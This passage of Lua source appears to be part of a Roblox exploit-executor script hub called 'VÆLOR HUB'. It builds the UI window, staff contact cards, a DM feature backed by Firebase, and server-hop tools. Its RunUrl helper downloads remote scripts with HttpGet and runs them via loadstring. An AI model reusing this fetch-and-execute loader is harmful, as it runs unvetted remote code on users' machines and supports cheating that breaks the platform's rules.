		TextTruncate = Enum.TextTruncate.AtEnd,
		ClearTextOnFocus = false,
		BorderSizePixel = 0,
		Parent = row,
	})
	addCorner(box, 7)
	addPadding(box, 0, 8, 0, 8)
	local stroke = addStroke(box, theme.AccentDark, 1, 0.3)

	window.Maid:Add(box.Focused:Connect(function()
		window:Tween(stroke, TI.Fast, { Color = theme.Accent })
	end))
	window.Maid:Add(box.FocusLost:Connect(function(enterPressed)
		window:Tween(stroke, TI.Fast, { Color = theme.AccentDark })
		safeCall(window, name, config.Callback, box.Text, enterPressed)
	end))

	local component = { Name = name, Instance = row }
	function component:GetText()
		return box.Text
	end
	function component:SetText(text)
		box.Text = tostring(text or "")
	end
	return component
end)

--==================================================================================================
-- Library:CreateWindow
--==================================================================================================
function Library:CreateWindow(config)
	config = config or {}

	-- Re-execution: destroys the previous instance with the same name (avoids duplicates/leaks)
	local env = getEnv()
	local name = tostring(config.Name or "Loader")
	local key = INSTANCE_KEY .. name
	local previous = env[key]
	if type(previous) == "table" and type(previous.Destroy) == "function" then
		pcall(function()
			previous:Destroy()
		end)
	end

	local self = setmetatable({
		Name = name,
		Theme = resolveTheme(config.Theme),
		Size = typeof(config.Size) == "UDim2" and config.Size or UDim2.fromOffset(400, 300),
		Maid = Maid.new(),
		Tweens = {},
		Tabs = {},
		GamesById = {},
		GameList = {},
		Gradients = {},
		State = { Minimized = false, PopupOpen = false },
		_destroyed = false,
		_tabCounter = 0,
		_notifyCounter = 0,
		_notifications = {},
		_userSelected = false,
		_rebinding = false,
		UserScale = math.clamp(tonumber(Config:Get("uiScale", 1)) or 1, 0.5, 1.5),
		Logs = {},
		_logListeners = {},
		ToggleKey = type(config.ToggleKey) == "string" and config.ToggleKey or nil,
	}, Window)

	env[key] = self

	local ok, err = pcall(function()
		self:_BuildGui()
		self:_BuildTopbar()
		self:_BuildTabArea()
		self:_BuildNotifications()
		self:_BuildFloatingButton()
		self:_StartAnimationLoop()

		-- Keyboard shortcut: show / hide the hub (key is configurable in Settings)
		self.Maid:Add(UserInputService.InputBegan:Connect(function(input, processed)
			if processed or self._rebinding or UserInputService:GetFocusedTextBox() then
				return
			end
			if input.UserInputType ~= Enum.UserInputType.Keyboard then
				return
			end
			if input.KeyCode.Name == (self.ToggleKey or Config:Get("toggleKey", "RightShift")) then
				if self.State.Minimized then
					self:Restore()
				else
					self:Minimize()
				end
			end
		end))

		if config.ShowSupportTab == true then -- Game Support tab removed: only built if explicitly requested
			local supportTab = self:CreateTab(SUPPORT_TAB_NAME, { Internal = true })
			self:_SetupSupportTab(supportTab)
		end
		self:RefreshTabs()
	end)

	if not ok then
		self:Destroy()
		error("[Library] Failed to create the window: " .. tostring(err), 2)
	end

	return self
end

--==================================================================================================
-- PART 2 — LOADER CONFIGURATION (USAGE)
--==================================================================================================
-- Load saved settings first (theme, UI scale, favorites, ...)
Config:Load()

local Loader = Library:CreateWindow({
	Name = "VÆLOR HUB",
	Theme = Config:Get("themeV2", "Purple"),
	Size = UDim2.fromOffset(600, 400),
	ShowSupportTab = false,
})

local DISCORD_LINK = "https://discord.gg/HHXF4QwTrq"
local HUB_VERSION = Library.Version
-- Raw link to a text file that contains only the latest version number (e.g. "1.2.0").
-- Leave empty to disable update checks.
local VERSION_URL = ""

-- Helper: runs a script from a raw link. Empty link = clear error notification instead of a crash.
local function RunUrl(url)
	if type(url) ~= "string" or url == "" then
		error("Link not set for this script yet.")
	end
	if not loadstring then
		error("Your executor does not support loadstring.")
	end

	local okGet, body = pcall(game.HttpGet, game, url)
	if not okGet then
		error("Download failed: " .. tostring(body))
	end
	if type(body) ~= "string" or body == "" then
		error("Link returned an empty response.")
	end
	if string.sub(body, 1, 1) == "<" or string.find(body, "^404") then
		error("Link is not a raw script (web page or 404).")
	end

	local fn, err = loadstring(body)
	if not fn then
		warn("[VAELOR] syntax error in: " .. url)
		error("Script has a syntax error: " .. tostring(err))
	end
	print("[VAELOR] running: " .. url)
	local okRun, runErr = xpcall(fn, function(e)
		return tostring(e) .. "\n" .. debug.traceback()
	end)
	if not okRun then
		warn("[VAELOR] FAILED: " .. url .. "\n" .. tostring(runErr))
		error("This script crashed (likely outdated): " .. tostring(runErr):match("^[^\n]*"), 0)
	end
end

-- Chat sender (works on new TextChatService and legacy chat) ------------------------------------
function Library.SendChat(msg)
	local ok = false
	pcall(function()
		local tcs = game:GetService("TextChatService")
		if tcs.ChatVersion == Enum.ChatVersion.TextChatService then
			local ch = tcs:FindFirstChild("TextChannels") and tcs.TextChannels:FindFirstChild("RBXGeneral")
			if ch then
				ch:SendAsync(msg)
				ok = true
			end
		end
	end)
	if ok then return true end
	pcall(function()
		local ev = game:GetService("ReplicatedStorage"):FindFirstChild("DefaultChatSystemChatEvents")
		local say = ev and ev:FindFirstChild("SayMessageRequest")
		if say then
			say:FireServer(msg, "All")
			ok = true
		end
	end)
	return ok
end

--==================================================================================================
-- INFO TAB (first tab): hub + discord, credits, live stats, rejoin / server hop
--==================================================================================================
local InfoPlayers = game:GetService("Players")
local InfoRunService = game:GetService("RunService")
local InfoStats = game:GetService("Stats")
local InfoTeleport = game:GetService("TeleportService")
local InfoHttp = game:GetService("HttpService")
local InfoTheme = Loader.Theme
local LocalPlayer = InfoPlayers.LocalPlayer

local Info = Loader:CreateTab("Info")

-- Hub + Discord button
local DiscordBtn = Info:CreateButton({
    Name = "VÆLOR HUB",
    Description = "Join our Discord for updates and new scripts",
    ButtonText = "Discord",
    Image = "rbxassetid://86136360691313",

    Callback = function()
        local copy = setclipboard or toclipboard
        if copy then
            copy(DISCORD_LINK)
            Loader:Notify({
                Title = "Discord",
                Content = "Invite link copied to clipboard!",
                Type = "Success",
                Duration = 3
            })
        else
            Loader:Notify({
                Title = "Discord",
                Content = DISCORD_LINK,
                Type = "Info",
                Duration = 8
            })
        end
    end,
})


-- Discord picture (asset 86136360691313): used on the Info button and on the hub's floating button.
-- The old downloaded Discord server icon is no longer used. LoadAssetImage tries rbxassetid first and then
-- the asset thumbnail, so it also works when the ID is a Model / not directly loadable.
task.spawn(function()
    local DISCORD_PIC = "86136360691313"
    local logo = DiscordBtn and DiscordBtn.Logo
    if logo then
        Library.LoadAssetImage(logo, DISCORD_PIC)
    end
    -- (the hub's floating button picture is loaded in Window:_BuildFloatingButton)
end)


-- OWNER / ADMIN contact cards (replaces the old "Credits" text) -------------------------------------
-- Each card looks like a user card (avatar, rank, name) and adds: live Roblox follower count, online
-- status, Send Friend Request, Follow, DM and (if the staff member is in Brookhaven) JOIN.
-- The staff member can switch DM / Follow+Friend / Join OFF from the ADMIN PANEL > Stats tab.
do
	local StarterGui = game:GetService("StarterGui")
	local GuiService = game:GetService("GuiService")
	local TextService = game:GetService("TextService")
	local FB = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app"
	local BROOKHAVEN_ID = 4924922222
	local DM_MAX = 200
	local DM_COOLDOWN = 30
	local httpReq = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
	local theme = InfoTheme
	local STAFF = {
		{ rank = "OWNER", name = "N0T_Z0RO100" },
		{ rank = "CO OWNER", name = "rdjrnkdmf" },
	}

	local function note(title, text, kind)
		Loader:Notify({ Title = title, Content = text, Type = kind or "Info", Duration = 4, Force = true })
	end

	local function copyText(text)
		local copy = setclipboard or toclipboard
		if copy then
			return pcall(copy, text)
		end
		return false
	end

	-- Firebase REST helper: returns ok, decoded JSON (or nil)
	local function fbReq(method, path, body)
		if not httpReq then
			return false, nil
		end
		local ok, res = pcall(httpReq, {
			Url = FB .. path,
			Method = method,
			Headers = { ["Content-Type"] = "application/json" },
			Body = body and InfoHttp:JSONEncode(body) or nil,
		})
		if not ok or type(res) ~= "table" then
			warn("[VAELOR] Firebase request failed (no response): " .. method .. " " .. path .. " - " .. tostring(res))
			return false, nil
		end
		local code = tonumber(res.StatusCode) or 0
		if not ((res.Success == true) or (code >= 200 and code < 300)) then
			warn("[VAELOR] Firebase request denied: " .. method .. " " .. path .. " - HTTP " .. tostring(code) .. " " .. tostring(res.Body))
			return false, nil
		end
		local data
		if type(res.Body) == "string" and res.Body ~= "" and res.Body ~= "null" then
			local okJ, dec = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
			if okJ then
				data = dec
			end
		end
		return true, data
	end

	local function httpBody(url)
		if httpReq then
			local ok, res = pcall(httpReq, { Url = url, Method = "GET" })
			if ok and type(res) == "table" and type(res.Body) == "string" and res.Body ~= "" then
				return res.Body
			end
		end
		local ok, body = pcall(game.HttpGet, game, url)
		if ok and type(body) == "string" and body ~= "" then
			return body
		end
		return nil
	end

	local function fetchFollowers(uid)
		local body = httpBody("https://friends.roblox.com/v1/users/" .. uid .. "/followers/count")
		if body then
			local ok, d = pcall(InfoHttp.JSONDecode, InfoHttp, body)
			if ok and type(d) == "table" and tonumber(d.count) then
				return tonumber(d.count)
			end
		end
		return nil
	end

	local function commas(n)
		local out = tostring(math.floor(n)):reverse():gsub("(%d%d%d)", "%1,"):reverse():gsub("^,", "")
		return out
	end

	local function timeAgo(t)
		local d = math.max(0, os.time() - (tonumber(t) or 0))
		if d < 60 then return "just now" end
		if d < 3600 then return math.floor(d / 60) .. " min ago" end
		if d < 86400 then return math.floor(d / 3600) .. " h ago" end
		return math.floor(d / 86400) .. " d ago"
	end
	Library.TimeAgo = timeAgo

	local RED, GREEN, BLUE = Color3.fromRGB(255, 0, 0), Color3.fromRGB(0, 255, 0), Color3.fromRGB(0, 0, 255)
	local function cycle(t)
		t = t % 1
		if t < 1 / 3 then
			return RED:Lerp(GREEN, t * 3)
		elseif t < 2 / 3 then
			return GREEN:Lerp(BLUE, (t - 1 / 3) * 3)
		end
		return BLUE:Lerp(RED, (t - 2 / 3) * 3)
	end

	-- Small styled button used by the cards and the DM popup
	local function makeButton(window, parent, text, pos, size, anchor, z)
		local b = create("TextButton", {
			AnchorPoint = anchor or Vector2.new(0, 0),
			Position = pos,
			Size = size,
			BackgroundColor3 = theme.Accent,
			AutoButtonColor = false,
			Text = text,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 12,
			BorderSizePixel = 0,
			ZIndex = z or 1,
			Parent = parent,
		})
		addCorner(b, 7)
		b:SetAttribute("on", true)
		local fx = window:_AddButtonFx(b, theme.Accent, theme.AccentLight)
		return b, fx
	end

	local function setButton(b, fx, on, text)
		b.Text = text
		b:SetAttribute("on", on)
		fx.Enabled = on
		fx.Base = on and theme.Accent or theme.SurfaceLight
		fx.Hover = on and theme.AccentLight or theme.SurfaceLight
		fx.Refresh()
		b.TextColor3 = on and theme.Text or theme.SubText
	end

	-- DM popup (small window on the screen) ------------------------------------------------------
	local dmGui, dmLast = nil, 0
	local function closeDM()
		if dmGui then
			dmGui:Destroy()
			dmGui = nil
		end
	end

	local function openDM(staff)
		closeDM()
		local sname = string.lower(staff.name)
		local gui = create("Frame", {
			Name = "VXDMPopup",
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = Color3.new(0, 0, 0),
			BackgroundTransparency = 0.5,
			BorderSizePixel = 0,
			Active = true,
			ZIndex = 200,
			Parent = Loader.Gui,
		})
		dmGui = gui
		local panel = create("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.38),
			Size = UDim2.fromOffset(310, 218),
			BackgroundColor3 = theme.Surface,
			BorderSizePixel = 0,
			ZIndex = 201,
			Parent = gui,
		})
		addCorner(panel, 10)
		addStroke(panel, theme.Accent, 1.5, 0.15)
		create("TextLabel", {
			Position = UDim2.fromOffset(12, 8),
			Size = UDim2.new(1, -24, 0, 20),
			BackgroundTransparency = 1,
			Text = "✉  DM " .. staff.rank .. "  ·  @" .. staff.name,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			ZIndex = 202,
			Parent = panel,
		})
		create("TextLabel", {
			Position = UDim2.fromOffset(12, 28),
			Size = UDim2.new(1, -24, 0, 16),
			BackgroundTransparency = 1,
			Text = "Goes to the " .. staff.rank .. "'s DMs tab. 1 message every " .. DM_COOLDOWN .. "s.",
			TextColor3 = theme.SubText,
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextXAlignment = Enum.TextXAlignment.Left,
			ZIndex = 202,
			Parent = panel,
		})
		local box = create("TextBox", {
			Position = UDim2.fromOffset(12, 52),
			Size = UDim2.new(1, -24, 0, 92),
			BackgroundColor3 = theme.SurfaceLight,
			BorderSizePixel = 0,
			ClearTextOnFocus = false,
			MultiLine = true,
			TextWrapped = true,
			Text = "",
			PlaceholderText = "Write your message...",
			PlaceholderColor3 = theme.SubText,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamMedium,
			TextSize = 13,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
			ZIndex = 202,
			Parent = panel,
		})
		addCorner(box, 7)
		addPadding(box, 6, 8, 6, 8)
		local counter = create("TextLabel", {
			Position = UDim2.fromOffset(12, 148),
			Size = UDim2.new(1, -24, 0, 14),
			BackgroundTransparency = 1,
			Text = "0 / " .. DM_MAX,
			TextColor3 = theme.SubText,
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextXAlignment = Enum.TextXAlignment.Right,
			ZIndex = 202,
			Parent = panel,
		})
		box:GetPropertyChangedSignal("Text"):Connect(function()
			local txt = box.Text
			local len = utf8.len(txt) or #txt
			if len > DM_MAX then
				txt = string.sub(txt, 1, (utf8.offset(txt, DM_MAX + 1) or (DM_MAX + 1)) - 1)
				box.Text = txt
				len = DM_MAX
			end
			counter.Text = len .. " / " .. DM_MAX
		end)

		local send, sendFx = makeButton(Loader, panel, "Send", UDim2.fromOffset(12, 172), UDim2.new(0.5, -15, 0, 34), nil, 202)
		local cancel, cancelFx = makeButton(Loader, panel, "Cancel", UDim2.new(1, -12, 0, 172), UDim2.new(0.5, -15, 0, 34), Vector2.new(1, 0), 202)
		cancelFx.Base = theme.SurfaceLight
		cancelFx.Hover = theme.AccentDark
		cancelFx.Refresh()

		local busy = false
		send.Activated:Connect(function()
			if busy then return end
			local text = (box.Text:gsub("%c", " "))
			text = (text:gsub("^%s+", ""):gsub("%s+$", ""))
			if text == "" then
				return note("DM", "Write a message first.", "Warning")
			end
			if dmLast > 0 and os.clock() - dmLast < DM_COOLDOWN then
				return note("DM", "Wait a little before sending another message.", "Warning")
			end
			if Library.BannedSet and Library.BannedSet[string.lower(LocalPlayer.Name)] then
				return note("DM", "You can't send messages.", "Error")
			end
			busy = true
			send.Text = "Sending..."
			local _, cfgNow = fbReq("GET", "/contactcfg/" .. sname .. ".json")
			if type(cfgNow) == "table" and cfgNow.dm == false then
				busy = false
				closeDM()
				return note("DM", "DMs are turned off right now.", "Warning")
			end
			local okS = fbReq("POST", "/dms/" .. sname .. ".json", {
				uid = LocalPlayer.UserId,
				name = LocalPlayer.Name,
				display = LocalPlayer.DisplayName,
				rank = Library.GetCardTitle and Library.GetCardTitle(LocalPlayer.Name) or "VÆLOR USER",
				text = text,
				t = os.time(),
				place = game.PlaceId,
			})
			busy = false
			if okS then
				dmLast = os.clock()
				closeDM()
				note("DM", "Message sent to the " .. staff.rank .. ".", "Success")
			else
				send.Text = "Send"
				note("DM", "Could not send. Try again.", "Error")
			end
		end)
		cancel.Activated:Connect(closeDM)
		Loader:AddCleanup(closeDM)
	end

	-- Contact card -------------------------------------------------------------------------------
	Library:RegisterComponent("ContactCard", function(tab, config)
		local window = tab.Window
		local row = tab:_CreateRow(208)
		local lname = string.lower(config.Username)
		local isMe = string.lower(LocalPlayer.Name) == lname
		local uid, cfg, pres = nil, {}, nil

		local solid = addStroke(row, RED, 2, 0.1)
		local avatar = create("ImageLabel", {
			Name = "Avatar",
			Position = UDim2.fromOffset(12, 12),
			Size = UDim2.fromOffset(56, 56),
			BackgroundColor3 = theme.SurfaceLight,
			BorderSizePixel = 0,
			Image = "",
			Parent = row,
		})
		addCorner(avatar, 28)
		local ring = addStroke(avatar, RED, 2, 0)
		-- Custom OWNER / ADMIN banner (same images as the Users tab cards)
		local banner = create("ImageLabel", {
			Name = "CardBanner",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Image = "",
			ImageTransparency = 0.45,
			ScaleType = Enum.ScaleType.Crop,
			ZIndex = 0,
			Parent = row,
		})
		addCorner(banner, 8)
		Library.LoadCardBanner(banner, config.Rank)

		local function label(name, y, h, text, color, font, size)
			return create("TextLabel", {
				Name = name,
				Position = UDim2.fromOffset(80, y),
				Size = UDim2.new(1, -92, 0, h),
				BackgroundTransparency = 1,
				Text = text,
				TextColor3 = color,
				Font = font,
				TextSize = size,
				TextXAlignment = Enum.TextXAlignment.Left,
				TextTruncate = Enum.TextTruncate.AtEnd,
				Parent = row,
			})
		end
		local title = label("Rank", 10, 18, config.Rank, RED, Enum.Font.GothamBold, 13)
		local nameLabel = label("DisplayName", 29, 20, config.Username, theme.Text, Enum.Font.GothamBold, 15)
		label("Username", 49, 16, "@" .. config.Username, theme.SubText, Enum.Font.GothamMedium, 12)
		local status = label("Status", 67, 16, "○ Checking...", theme.SubText, Enum.Font.GothamBold, 12)
		local followers = label("Followers", 85, 16, "👥 Followers: ...", theme.AccentLight, Enum.Font.GothamBold, 12)

		local friendBtn, friendFx = makeButton(window, row, "➕ Send Friend Request", UDim2.fromOffset(12, 108), UDim2.new(1, -24, 0, 28))
		local followBtn, followFx = makeButton(window, row, "⭐ Follow on Roblox", UDim2.fromOffset(12, 140), UDim2.new(1, -24, 0, 28))
		local dmBtn, dmFx = makeButton(window, row, "✉ DM " .. config.Rank, UDim2.fromOffset(12, 172), UDim2.new(0.5, -15, 0, 28))
		local joinBtn, joinFx = makeButton(window, row, "🚀 JOIN SERVER", UDim2.new(1, -12, 0, 172), UDim2.new(0.5, -15, 0, 28), Vector2.new(1, 0))

		if isMe then
			row.Size = UDim2.new(1, 0, 0, 108)
			for _, b in ipairs({ friendBtn, followBtn, dmBtn, joinBtn }) do
				b.Visible = false
			end
		end

		-- RGB border / ring / rank like the OWNER and ADMIN user cards
		local conn
		conn = InfoRunService.Heartbeat:Connect(function()
			if not row.Parent then
				conn:Disconnect()
				return
			end
			local c = cycle(os.clock() / 3)
			solid.Color = c
			ring.Color = c
			title.TextColor3 = c
		end)
		window.Maid:Add(conn)

		local function profileUrl()
			return "https://www.roblox.com/users/" .. tostring(uid) .. "/profile"
		end
		local function findInServer()
			for _, p in ipairs(InfoPlayers:GetPlayers()) do
				if string.lower(p.Name) == lname then
					return p
				end
			end
			return nil
		end
		local function isFresh()
			return pres ~= nil and pres.online == true and math.abs(os.time() - (tonumber(pres.t) or 0)) <= 150
		end

		local function applyState()
			if not row.Parent then return end
			local plr = findInServer()
			local fresh = isFresh()
			if isMe then
				status.Text = "● You"
				status.TextColor3 = theme.Success
				return
			elseif plr then
				status.Text = "● In your server"
				status.TextColor3 = theme.Success
			elseif fresh and tonumber(pres.place) == BROOKHAVEN_ID then
				status.Text = "● Online · Brookhaven"
				status.TextColor3 = theme.Success
			elseif fresh then
				status.Text = "● Online · " .. string.sub(tostring(pres.game or "another game"), 1, 28)
				status.TextColor3 = theme.Warning
			else
				status.Text = "○ Offline"
				status.TextColor3 = theme.SubText
			end
			local followOn = cfg.follow ~= false
			setButton(friendBtn, friendFx, followOn, followOn and "➕ Send Friend Request" or "Friend Request OFF")
			setButton(followBtn, followFx, followOn, followOn and "⭐ Follow on Roblox" or "Follow OFF")
			local dmOn = cfg.dm ~= false
			setButton(dmBtn, dmFx, dmOn, dmOn and ("✉ DM " .. config.Rank) or "DM OFF")
			local why
			if cfg.join == false then
				why = "Join OFF"
			elseif plr then
				why = "Already here"
			elseif not fresh then
				why = "Join (offline)"
			elseif tonumber(pres.place) ~= BROOKHAVEN_ID then
				why = "Not in Brookhaven"
			elseif pres.priv == true then
				why = "Private server"
			elseif type(pres.job) ~= "string" or pres.job == "" then
				why = "Join (no server id)"
			end
			setButton(joinBtn, joinFx, why == nil, why or "🚀 JOIN SERVER")
		end
		applyState()

		window.Maid:Add(friendBtn.Activated:Connect(function()
			if not friendBtn:GetAttribute("on") then return end
			if not uid then
				return note("Friend Request", "Loading profile... try again in a moment.", "Warning")
			end
			local okF, already = pcall(function() return LocalPlayer:IsFriendsWith(uid) end)
			if okF and already then
				return note("Friend Request", "You are already friends with " .. config.Username .. ".", "Success")
			end
			local plr = findInServer()
			if plr then
				local okP = pcall(function() StarterGui:SetCore("PromptSendFriendRequest", plr) end)
				if okP then
					return note("Friend Request", "Confirm the friend request on your screen.", "Info")
				end
			end
			copyText(profileUrl())
			note("Friend Request", config.Username .. " is not in this server. Profile link copied - open it and tap Add Friend.", "Info")
		end))

		window.Maid:Add(followBtn.Activated:Connect(function()
			if not followBtn:GetAttribute("on") then return end
			if not uid then
				return note("Follow", "Loading profile... try again in a moment.", "Warning")
			end
			copyText(profileUrl())
			pcall(function() GuiService:OpenBrowserWindow(profileUrl()) end)
			note("Follow", "Profile link copied - open it and tap Follow.", "Info")
		end))

		window.Maid:Add(dmBtn.Activated:Connect(function()
			if not dmBtn:GetAttribute("on") then return end
			openDM({ rank = config.Rank, name = config.Username })
		end))

		window.Maid:Add(joinBtn.Activated:Connect(function()
			if not joinBtn:GetAttribute("on") then return end
			if not isFresh() or type(pres.job) ~= "string" then
				return note("Join", config.Rank .. " went offline.", "Warning")
			end
			note("Join", "Teleporting to the " .. config.Rank .. "...", "Info")
			pcall(function()
				InfoTeleport:TeleportToPlaceInstance(tonumber(pres.place) or BROOKHAVEN_ID, pres.job, LocalPlayer)
			end)
		end))

		-- resolve the user id once, then refresh status + follower count every 15 seconds
		task.spawn(function()
			local okU, id = pcall(InfoPlayers.GetUserIdFromNameAsync, InfoPlayers, config.Username)
			if okU and tonumber(id) then
				uid = tonumber(id)
				avatar.Image = "rbxthumb://type=AvatarHeadShot&id=" .. uid .. "&w=150&h=150"
				local body = httpBody("https://users.roblox.com/v1/users/" .. uid)
				if body then
					local okJ, d = pcall(InfoHttp.JSONDecode, InfoHttp, body)
					if okJ and type(d) == "table" and type(d.displayName) == "string" and d.displayName ~= "" then
						nameLabel.Text = d.displayName
					end
				end
			end
			while row.Parent and not window._destroyed do
				local _, c = fbReq("GET", "/contactcfg/" .. lname .. ".json")
				cfg = type(c) == "table" and c or {}
				local _, p = fbReq("GET", "/staffpresence/" .. lname .. ".json")
				pres = type(p) == "table" and p or nil
				if uid then
					local n = fetchFollowers(uid)
					if n then
						followers.Text = "👥 Followers: " .. commas(n)
					end
				end
				applyState()
				for _ = 1, 15 do
					if not row.Parent or window._destroyed then return end
					task.wait(1)
				end
			end
		end)

		return {
			Instance = row,
			Remove = function()
				if row.Parent then
					row:Destroy()
				end
			end,
		}
	end)

	-- One message in the DMs tab of the ADMIN PANEL ----------------------------------------------
	Library:RegisterComponent("DMCard", function(tab, config)
		local window = tab.Window
		local text = tostring(config.Text or "")
		local textH = TextService:GetTextSize(text, 13, Enum.Font.GothamMedium, Vector2.new(420, 10000)).Y
		local y = 50
		local row = tab:_CreateRow(y + textH + 8 + 28 + 10)
		if config.Order then
			row.LayoutOrder = config.Order
		end
		create("TextLabel", {
			Position = UDim2.fromOffset(12, 8),
			Size = UDim2.new(1, -24, 0, 18),
			BackgroundTransparency = 1,
			Text = tostring(config.Display) .. "  (@" .. tostring(config.Username) .. ")",
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Parent = row,
		})
		create("TextLabel", {
			Position = UDim2.fromOffset(12, 27),
			Size = UDim2.new(1, -24, 0, 16),
			BackgroundTransparency = 1,
			Text = tostring(config.Rank or "VÆLOR USER") .. "  ·  " .. timeAgo(config.Time),
			TextColor3 = theme.AccentLight,
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextXAlignment = Enum.TextXAlignment.Left,
			Parent = row,
		})
		create("TextLabel", {
			Position = UDim2.fromOffset(12, y - 2),
			Size = UDim2.new(1, -24, 0, textH + 2),
			BackgroundTransparency = 1,
			Text = text,
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamMedium,
			TextSize = 13,
			TextWrapped = true,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
			Parent = row,
		})
		local by = y + textH + 8
		local copyBtn, delBtn
		if config.OnReply then
			copyBtn = makeButton(window, row, "Copy", UDim2.fromOffset(12, by), UDim2.new(1 / 3, -12, 0, 28))
			local replyBtn = makeButton(window, row, "Reply", UDim2.new(1 / 3, 4, 0, by), UDim2.new(1 / 3, -8, 0, 28))
			delBtn = makeButton(window, row, "Delete", UDim2.new(1, -12, 0, by), UDim2.new(1 / 3, -12, 0, 28), Vector2.new(1, 0))
			window.Maid:Add(replyBtn.Activated:Connect(function()
				config.OnReply()
			end))
		else
			copyBtn = makeButton(window, row, "Copy @" .. tostring(config.Username), UDim2.fromOffset(12, by), UDim2.new(0.5, -15, 0, 28))
			delBtn = makeButton(window, row, "Delete", UDim2.new(1, -12, 0, by), UDim2.new(0.5, -15, 0, 28), Vector2.new(1, 0))
		end
		window.Maid:Add(copyBtn.Activated:Connect(function()
			if config.OnCopy then config.OnCopy() end
		end))
		window.Maid:Add(delBtn.Activated:Connect(function()
			if config.OnDelete then config.OnDelete() end
		end))
		return {
			Instance = row,
			Remove = function()
				if row.Parent then
					row:Destroy()
				end
			end,
		}
	end)

	Info:CreateSection({ Text = "Owner & Co-Owner" })
	for _, st in ipairs(STAFF) do
		Info:CreateContactCard({ Rank = st.rank, Username = st.name })
	end
end


Info:CreateSection({ Text = "Server Info" })
local PlayerStat = Info:CreateStat({ Name = "Player Count", Value = "-" })
local GameStat = Info:CreateStat({ Name = "Current Game", Value = "Loading..." })
local FpsStat = Info:CreateStat({ Name = "FPS", Value = "-" })
local PingStat = Info:CreateStat({ Name = "Ping", Value = "-" })

-- Game name (cached by the library)
fetchGameInfo(game.PlaceId, function(info)
	if GameStat and not Loader._destroyed then
		GameStat:SetValue(info.Name)
	end
end)

-- FPS counter (frames counted on Heartbeat, read every 0.5s)
local fpsFrames = 0
Loader:AddCleanup(InfoRunService.Heartbeat:Connect(function()
	fpsFrames += 1
end))

local function getPing()
	local ok, value = pcall(function()
		return InfoStats.Network.ServerStatsItem["Data Ping"]:GetValue()
	end)
	if ok and type(value) == "number" then
		return math.floor(value + 0.5)
	end
	local ok2, fallback = pcall(function()
		return LocalPlayer:GetNetworkPing() * 2000
	end)
	if ok2 and type(fallback) == "number" then
		return math.floor(fallback + 0.5)
	end
	return nil
end

task.spawn(function()
	local lastCheck = os.clock()
	while not Loader._destroyed do
		task.wait(0.5)
		if Loader._destroyed then
			break
		end

		local now = os.clock()
		local fps = math.floor(fpsFrames / math.max(now - lastCheck, 0.001) + 0.5)
		fpsFrames = 0
		lastCheck = now

		if PlayerStat then
			PlayerStat:SetValue(#InfoPlayers:GetPlayers() .. " / " .. InfoPlayers.MaxPlayers)
		end
		if FpsStat then
			local color = fps >= 50 and InfoTheme.Success or (fps >= 30 and InfoTheme.Warning or InfoTheme.Error)
			FpsStat:SetValue(tostring(fps), color)
		end
		if PingStat then
			local ping = getPing()
			if ping then
				local color = ping < 80 and InfoTheme.Success or (ping < 150 and InfoTheme.Warning or InfoTheme.Error)
				PingStat:SetValue(ping .. " ms", color)
			else
				PingStat:SetValue("N/A")
			end
		end
	end
end)

-- Rejoin / Server hop
Info:CreateSection({ Text = "Server Actions" })

Info:CreateButton({
	Name = "Rejoin",
	Description = "Reconnect to the game (same server if others are in it)",
	ButtonText = "Rejoin",
	Callback = function()
		Loader:Notify({ Title = "Rejoin", Content = "Rejoining...", Type = "Info", Duration = 3 })
		if #InfoPlayers:GetPlayers() <= 1 then
			InfoTeleport:Teleport(game.PlaceId, LocalPlayer)
		else
			InfoTeleport:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
		end
	end,
})

Info:CreateButton({
	Name = "Server Hop",
	Description = "Join a different public server of this game",
	ButtonText = "Server Hop",
	Callback = function()
		local candidates = {}
		local cursor = nil

		for _ = 1, 3 do -- check up to 3 pages (100 servers each)
			local url = ("https://games.roblox.com/v1/games/%s/servers/Public?sortOrder=Asc&limit=100"):format(tostring(game.PlaceId))
			if cursor then
				url ..= "&cursor=" .. cursor
			end

			local okGet, body = pcall(function()
				return game:HttpGet(url)
			end)
			if not okGet then
				error("Could not reach the Roblox server list.")
			end

			local okJson, data = pcall(function()
				return InfoHttp:JSONDecode(body)
			end)
			if not okJson or type(data) ~= "table" or type(data.data) ~= "table" then
				error("Unexpected response from the server list.")
			end

			for _, server in ipairs(data.data) do
				if server.id ~= game.JobId
					and type(server.playing) == "number"
					and type(server.maxPlayers) == "number"
					and server.playing < server.maxPlayers - 1
				then
					table.insert(candidates, server.id)
				end
			end

			if #candidates > 0 or not data.nextPageCursor then
				break
			end
			cursor = data.nextPageCursor
		end

		if #candidates == 0 then
			Loader:Notify({ Title = "Server Hop", Content = "No other available servers found.", Type = "Warning", Duration = 4 })
			return
		end

		Loader:Notify({ Title = "Server Hop", Content = "Joining a new server...", Type = "Info", Duration = 3 })
		InfoTeleport:TeleportToPlaceInstance(game.PlaceId, candidates[math.random(1, #candidates)], LocalPlayer)
	end,
})

--==================================================================================================
-- USERS TAB: "VÆLOR USER" card (profile picture + display name + @username)
--==================================================================================================
Library:RegisterComponent("UserCard", function(tab, config)
	local theme = tab.Window.Theme
	local hasExecutor = config.Executor ~= nil
	local row, stroke = tab:_CreateRow(hasExecutor and 92 or 78)
